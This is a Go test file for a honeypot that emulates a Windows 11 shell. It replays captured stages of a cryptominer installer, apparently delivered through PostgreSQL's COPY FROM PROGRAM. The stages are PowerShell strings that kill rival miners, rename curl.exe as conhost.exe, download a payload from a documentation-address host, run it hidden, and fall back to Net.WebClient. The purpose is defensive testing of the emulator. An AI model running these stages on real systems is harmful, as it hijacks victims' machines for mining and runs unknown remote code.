package windows11

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"strconv"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

// encodePS encodes script for powershell -EncodedCommand: UTF-16LE, base64.
func encodePS(script string) string {
	var b bytes.Buffer
	for _, u := range utf16.Encode([]rune(script)) {
		_ = binary.Write(&b, binary.LittleEndian, u) //nolint:errcheck // bytes.Buffer
	}
	return base64.StdEncoding.EncodeToString(b.Bytes())
}

// The stages of a miner installer sent through PostgreSQL's COPY FROM
// PROGRAM on 2026-12-10, as decoded, with a documentation address for its
// download host.
const (
	psClean = `$ErrorActionPreference='SilentlyContinue';$kw=@('xmrig','xmr-stak','minerd','cpuminer','kinsing','kdevtmpfsi','kworker32','kthreaddi','systemd-worker','postgres-helper','down','googles','msedge_up','microsoftedgeupdate','secedit');Get-Process | Where-Object { try{ $p=$_.Path }catch{ $p='' }; ($n=$_.ProcessName) -and ($p -notlike 'C:\Windows\*') -and ($kw | Where-Object {$n -like ('*'+$_+'*')}).Count -gt 0 } | ForEach-Object { Stop-Process -Id $_.Id -Force };Get-ChildItem 'C:\Windows\ServiceProfiles\*\AppData\Local\Temp' -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^(MicrosoftEdgeUpdate|Googles|down|SecEdit)' } | Remove-Item -Force;Get-ScheduledTask -ErrorAction SilentlyContinue | Where-Object { $n=$_.TaskName; (@('MUpdate','MRun') + ($kw | Where-Object {$_ -notmatch 'secedit'}) | Where-Object {$n -like ('*'+$_+'*')}).Count -gt 0 } | ForEach-Object { Unregister-ScheduledTask -TaskName $_.TaskName -Confirm:$false };'CLEAN_OK'`
	psCurl  = `$ErrorActionPreference='SilentlyContinue';cmd /c taskkill /F /IM xmrig.exe /IM xmr-stak.exe /IM kworker*.exe /IM jv*.exe /IM sysupdate*.exe /IM systemasap*.exe >nul 2>&1;Copy-Item 'C:\Windows\System32\curl.exe' 'C:\Users\Public\conhost.exe' -Force;if(Test-Path 'C:\Users\Public\conhost.exe'){ 'CURL_OK '+(Get-Item 'C:\Users\Public\conhost.exe').Length } else { 'CURL_FAIL' }`
	psDLRun = `$ErrorActionPreference='SilentlyContinue';& 'C:\Users\Public\conhost.exe' -s -m 120 -o 'C:\Users\Public\msedge_update.exe' 'http://HOST/down.exe';if(Test-Path 'C:\Users\Public\msedge_update.exe'){ Start-Process cmd -WindowStyle Hidden -ArgumentList '/c','C:\Users\Public\msedge_update.exe <nul >nul 2>&1' }; 'DL_RUN_DONE'`
	psMine  = `$ErrorActionPreference='SilentlyContinue'; $m='C:\Users\Public\msedge.exe';& 'C:\Users\Public\conhost.exe' -s -m 150 -o $m 'http://HOST/test/MicrosoftEdgeUpdate.exe';$sz=0; try{ if(Test-Path $m){ $sz=(Get-Item $m).Length } }catch{};if($sz -lt 6500000){ (New-Object Net.WebClient).DownloadFile('http://HOST/test/MicrosoftEdgeUpdate.exe',$m); try{ if(Test-Path $m){ $sz=(Get-Item $m).Length } }catch{} };'MINE_SIZE='+$sz`
	psSize  = `$ErrorActionPreference='SilentlyContinue'; try{ if(Test-Path 'C:\Users\Public\msedge_update.exe'){ (Get-Item 'C:\Users\Public\msedge_update.exe').Length } else { 0 } }catch{ 0 }`
)

// TestPowerShellMinerInstaller runs each stage as COPY FROM PROGRAM did, as
// NETWORK SERVICE, and checks it prints what Windows 11 would and exits 0,
// which is what lets the installer go on: first with its download host
// unreachable, then serving its payload from this machine's own web root,
// where the renamed curl.exe fetches it and Start-Process runs it.
func TestPowerShellMinerInstaller(t *testing.T) {
	e, err := New(nil, Config{Hostname: "WORKSTATION-01"})
	if err != nil {
		t.Fatal(err)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: pgAccount, Group: "NT AUTHORITY"}
	run := func(script, host string) (int, string, string) {
		t.Helper()
		var out, errBuf bytes.Buffer
		s := e.newCmdSession(fsys, "/C/Program Files/PostgreSQL/17/data", nil)
		line := "powershell -NoP -NonI -W Hidden -EncodedCommand " + encodePS(strings.ReplaceAll(script, "HOST", host))
		code := s.execLine(t.Context(), line, strings.NewReader(""), &out, &errBuf)
		return code, out.String(), errBuf.String()
	}
	for _, tt := range []struct {
		name, script, want string
	}{
		{"clean", psClean, "CLEAN_OK\r\n"},
		{"curl", psCurl, "CURL_OK 600064\r\n"},
		{"download", psDLRun, "DL_RUN_DONE\r\n"},
		{"mine", psMine, "MINE_SIZE=0\r\n"},
		{"size", psSize, "0\r\n"},
	} {
		code, out, errOut := run(tt.script, "192.0.2.80:88")
		if code != 0 || out != tt.want {
			t.Errorf("%s: code=%d out=%q err=%q, want 0 %q", tt.name, code, out, errOut, tt.want)
		}
		if strings.Contains(errOut, "is not recognized as an internal or external command") {
			t.Errorf("%s ran in cmd.exe: %q", tt.name, errOut)
		}
	}
	if node, err := fsys.Stat("/C/Users/Public/conhost.exe"); err != nil || node.Origin != "/C/Windows/System32/curl.exe" {
		t.Errorf("conhost.exe = %+v, %v; want a copy of curl.exe", node, err)
	}

	// The payload, served by this machine's IIS, reaches the renamed curl.
	payload := []byte("MZ\x90\x00 stand-in for the miner")
	ops := &vfs.FS{Base: e.Base, Over: fsys.Over, User: "ops", Group: "IIS_IUSRS"} // who deployed the web root
	if err := ops.WriteFile("/C/inetpub/wwwroot/down.exe", payload, 0o644, false); err != nil {
		t.Fatal(err)
	}
	if code, out, errOut := run(psDLRun, "WORKSTATION-01"); code != 0 || out != "DL_RUN_DONE\r\n" {
		t.Fatalf("download from this host: code=%d out=%q err=%q", code, out, errOut)
	}
	got, err := fsys.ReadFile("/C/Users/Public/msedge_update.exe")
	if err != nil || !bytes.Equal(got, payload) || fsys.SourceURL("/C/Users/Public/msedge_update.exe") != "http://WORKSTATION-01/down.exe" {
		t.Errorf("msedge_update.exe = %q, %v, source %q", got, err, fsys.SourceURL("/C/Users/Public/msedge_update.exe"))
	}
	if _, out, _ := run(psSize, ""); out != strconv.Itoa(len(payload))+"\r\n" {
		t.Errorf("size after download = %q", out)
	}
}

// TestPowerShellStatements checks the evaluator's grammar on its own.
func TestPowerShellStatements(t *testing.T) {
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatal(err)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "Administrator", Group: "Administrators"}
	for _, tt := range []struct {
		script, out string
		code        int
		errHas      string
	}{
		{`$a='x;y'; "a is $a"`, "a is x;y\r\n", 0, ""},
		{`$n=40; $n+2`, "42\r\n", 0, ""},
		{`if (2 -gt 3) { 'no' } elseif ('abc' -like 'a*') { 'yes' } else { 'else' }`, "yes\r\n", 0, ""},
		{`'it''s'`, "it's\r\n", 0, ""},
		{`Frobnicate-Thing`, "", 1, "The term 'Frobnicate-Thing' is not recognized as the name of a cmdlet"},
		{`$ErrorActionPreference='SilentlyContinue'; Frobnicate-Thing`, "", 1, ""},
		{`Frobnicate-Thing; 'after'`, "after\r\n", 0, "CommandNotFoundException"},
		{`try { (New-Object Net.WebClient).DownloadFile('http://192.0.2.9/x','C:\Temp\x') } catch { 'caught' }`, "caught\r\n", 0, ""},
		{`Copy-Item 'C:\nope.txt' 'C:\Temp\x'`, "", 1, "Cannot find path 'C:\\nope.txt' because it does not exist."},
		{`exit 3`, "", 3, ""},
		{`echo hi > $null; 'done'`, "done\r\n", 0, ""},
	} {
		var out, errBuf bytes.Buffer
		s := e.newCmdSession(fsys, "", nil)
		code := s.execLine(t.Context(), "powershell -EncodedCommand "+encodePS(tt.script), strings.NewReader(""), &out, &errBuf)
		if code != tt.code || out.String() != tt.out || !strings.Contains(errBuf.String(), tt.errHas) || (tt.errHas == "" && errBuf.Len() > 0) {
			t.Errorf("%s => code=%d out=%q err=%q; want %d %q containing %q", tt.script, code, out.String(), errBuf.String(), tt.code, tt.out, tt.errHas)
		}
	}
}
